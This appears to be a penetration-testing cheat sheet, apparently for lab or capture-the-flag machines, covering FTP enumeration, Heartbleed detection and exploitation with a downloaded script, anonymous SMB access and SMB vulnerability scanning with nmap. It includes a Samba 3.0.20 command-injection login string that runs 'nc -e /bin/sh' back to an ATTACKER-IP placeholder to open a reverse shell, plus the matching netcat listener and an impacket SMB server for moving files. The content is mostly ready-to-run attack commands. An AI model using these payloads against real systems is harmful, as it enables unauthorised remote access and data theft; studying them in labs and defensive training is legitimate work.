## FTP ENUM

`nmap -p 21 --script=ftp* -oN ftpnmap.txt $TARGET`


## HeartBleed

### How to find it?


If from your scan you see a low apache version **example: Apache 2.2.22**

search to see if it is EOL or not. If it is, run the following command:

`nmap -A --script vuln 10.10.10.3`

### How to Exploit Heartbleed

If you find that it is vulnerable to **Heartbleed**

Download and five it `chmod 755` to the following exploit:

`https://gist.github.com/eelsivart/10174134`

### How to run the Exploit

`python heartbleed.py -n 100 10.10.10.79` **= Run it 100 times**


***

## SMB SAMBA

### SAM VULN NMAP
`ls /usr/share/nmap/scripts/ | grep "smb-vuln"`


### SAMBA 3.0.20 Manual Exploit

`nmap -T4 -sS -sC -Pn -A --script smb-vuln* ip`

**Log in anonymous:**

Connect to client without user name or password:

`smbclient //ip/tmp`

**You can recursively download the SMB share too. Submit the username and password as nothing.**

`smbget -R smb://<ip>/anonymous`

**Spin shell after logging in anonymous**

**logon "./=`nohup nc -e /bin/sh ATTACKER-IP ATTACKER-PORT"**

**ENUMERATE RPC**

`nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount 10.10.129.16`



**from attacker listen on port coming form samba:**

`nc -nlvp 4444`


### NMAP SMB SCRIPTS

**Enum4linux**

Enum4linux is a tool for enumerating information from Windows and Samba systems. It attempts to offer similar functionality to enum.exe formerly available from www.bindview.com. It is written in Perl and is basically a wrapper around the Samba tools smbclient, rpclient, net and nmblookup. `enum4linux -U -o 192.168.1.200` https://tools.kali.org/information-gathering/enum4linux

**SMB Users and share Scan**

``nmap -p 445 -vv --script=smb-enum-shares.nse,smb-enum-users.nse ip``

### SMB Vulnerability Scan
`nmap -p 445 --script=smb-vuln-conficker.nse,smb-vuln-cve2009-3103.nse,smb-vuln-cve-2017-7494.nse,smb-vuln-ms06-025.nse,smb-vuln-ms07-029.nse,smb-vuln-ms08-067.nse,smb-vuln-ms10-054.nse,smb-vuln-ms10-061.nse,smb-vuln-ms17-010.nse,smb-vuln-regsvc-dos.nse 10.10.41.106`

`nmap -p 445 -vv --script=smb-vuln-cve2009-3103.nse,smb-vuln-ms06-025.nse,smb-vuln-ms07-029.nse,smb-vuln-ms08-067.nse,smb-vuln-ms10-054.nse,smb-vuln-ms10-061.nse,smb-vuln-ms17-010.nse ip`

`nmap –script smb-check-vulns.nse –script-args=unsafe=1 -p445 ip`

`nmap --script=smb-check-vulns.nse x.x.x.x`

### Create a SMB Server

**in kali hosting a smb server**

`impacket-smbserver ShareFolder pwd`

**In windows**

`New-PSDrive -Name "Followme" -PSProvider "FileSystem" -Root "\ip\ShareFolder"`
